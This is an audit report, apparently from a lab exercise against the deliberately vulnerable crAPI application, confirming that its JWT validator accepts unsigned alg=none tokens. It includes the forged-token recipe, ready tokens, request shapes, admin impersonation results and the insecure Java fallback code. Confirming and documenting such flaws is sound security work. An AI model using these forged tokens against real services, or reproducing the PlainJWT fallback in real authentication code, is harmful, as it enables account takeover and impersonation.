# H8 Audit — JWT alg=none (PlainJWT) accepted as valid

**Hypothesis**: JwtProvider.validateJwtToken accepts unsigned alg=none (PlainJWT) tokens as valid, allowing forged Bearer tokens via POST /identity/api/auth/verify and any code path that calls validateJwtToken.

**Auditor method**: Independent live reproduction only (own payloads/markers). No verifier evidence consulted. Source under `targets/crapi/` consulted only after live confirmation to map the code path.

**Target**: http://localhost:8888  
**Date**: 2026-08-03  
**Result**: **audited-confirmed**

---

## Success criterion (self-defined)

1. An unsigned JWT (`alg: none`, empty signature segment) submitted to `POST /identity/api/auth/verify` must be treated as valid (HTTP 200 / success message), while a broken signed token and junk must not.
2. Optionally strengthen: the same forged token as `Authorization: Bearer` must open authenticated endpoints for a real user subject without ever knowing a private key.

---

## Independent payload construction

Token built locally (Python, no library that “knows” crAPI). Marker subject for verify-only tests: `auditor-h8-marker-20260803@audit.local`.

```
header  = base64url({"alg":"none","typ":"JWT"})
payload = base64url({"sub":"<subject>","role":"ROLE_USER","iat":1700000000})
token   = header + "." + payload + "."   # empty signature segment
```

Example token A (verify test):

```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhdWRpdG9yLWg4LW1hcmtlci0yMDI2MDgwM0BhdWRpdC5sb2NhbCIsInJvbGUiOiJST0xFX1VTRVIiLCJpYXQiOjE3MDAwMDAwMDB9.
```

---

## Live tests — POST /identity/api/auth/verify

| Case | Result |
|------|--------|
| alg=none + trailing empty sig (A) | **HTTP 200** `{"message":"The token is a valid JWT token","status":200}` |
| alg=none minimal header (B) | **HTTP 200** same success body |
| alg=none without trailing dot (C) | HTTP 401 invalid (not a well-formed unsecured JWT) |
| Fake RS256 signature (negative) | HTTP 401 invalid |
| Junk `not.a.jwt!!!` (negative) | HTTP 401 invalid |

Request shape used:

```http
POST /identity/api/auth/verify HTTP/1.1
Host: localhost:8888
Content-Type: application/json

{"token":"<forged alg=none JWT>"}
```

---

## Live tests — Bearer auth (same validator path)

Forged unsecured JWT with `sub=admin@example.com` (no private key, no login):

```http
Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbkBleGFtcGxlLmNvbSIsInJvbGUiOiJhZG1pbiJ9.
```

| Endpoint | Observed |
|----------|----------|
| GET /identity/api/v2/user/dashboard | **HTTP 200** Admin profile (id=5, email admin@example.com, credit 100.0, …) |
| GET /workshop/api/shop/products | **HTTP 200** product list + credit |
| GET /identity/api/v2/vehicle/vehicles | **HTTP 200** vehicle records for that user |
| same token, unknown sub (marker email) on dashboard | HTTP 404 “Given Email is not registered!” (shows JWT accepted; user lookup then fails) |

Forgery of a real subject’s identity is therefore sufficient to fully authenticate without cryptographic material.

---

## Independent source mapping (post-reproduction)

`targets/crapi/services/identity/src/main/java/com/crapi/config/JwtProvider.java` — `validateJwtToken`:

1. Attempts `SignedJWT.parse` + signature verify (RS256 / HS256 confusion paths).
2. On `ParseException`, falls back to `PlainJWT.parse(authToken)` and **returns `true`** if parsing succeeds (no cryptographic check).

```java
} catch (ParseException e) {
  try {
    PlainJWT jwt = PlainJWT.parse(authToken);
    return true;
  } catch (ParseException parseException) {
    ...
  }
}
```

Call chain for verify API:  
`AuthController.verifyJwtToken` → `UserServiceImpl.verifyJwtToken` → `jwtProvider.validateJwtToken(token)`.

Bearer path: `JwtAuthTokenFilter` / `getUserFromToken` calls the same `validateJwtToken` before reading `sub` via `getUserNameFromJwtToken` (which uses `JWTParser.parse` without signature verification).

---

## Conclusion

Reproduced independently against the live gym: unsigned `alg=none` JWTs are accepted as valid by `validateJwtToken`, exposed directly on `POST /identity/api/auth/verify`, and usable as Bearer credentials to impersonate existing users (demonstrated with `admin@example.com`). Negative controls (bad signature, junk) correctly fail. **audit_status: audited-confirmed**.
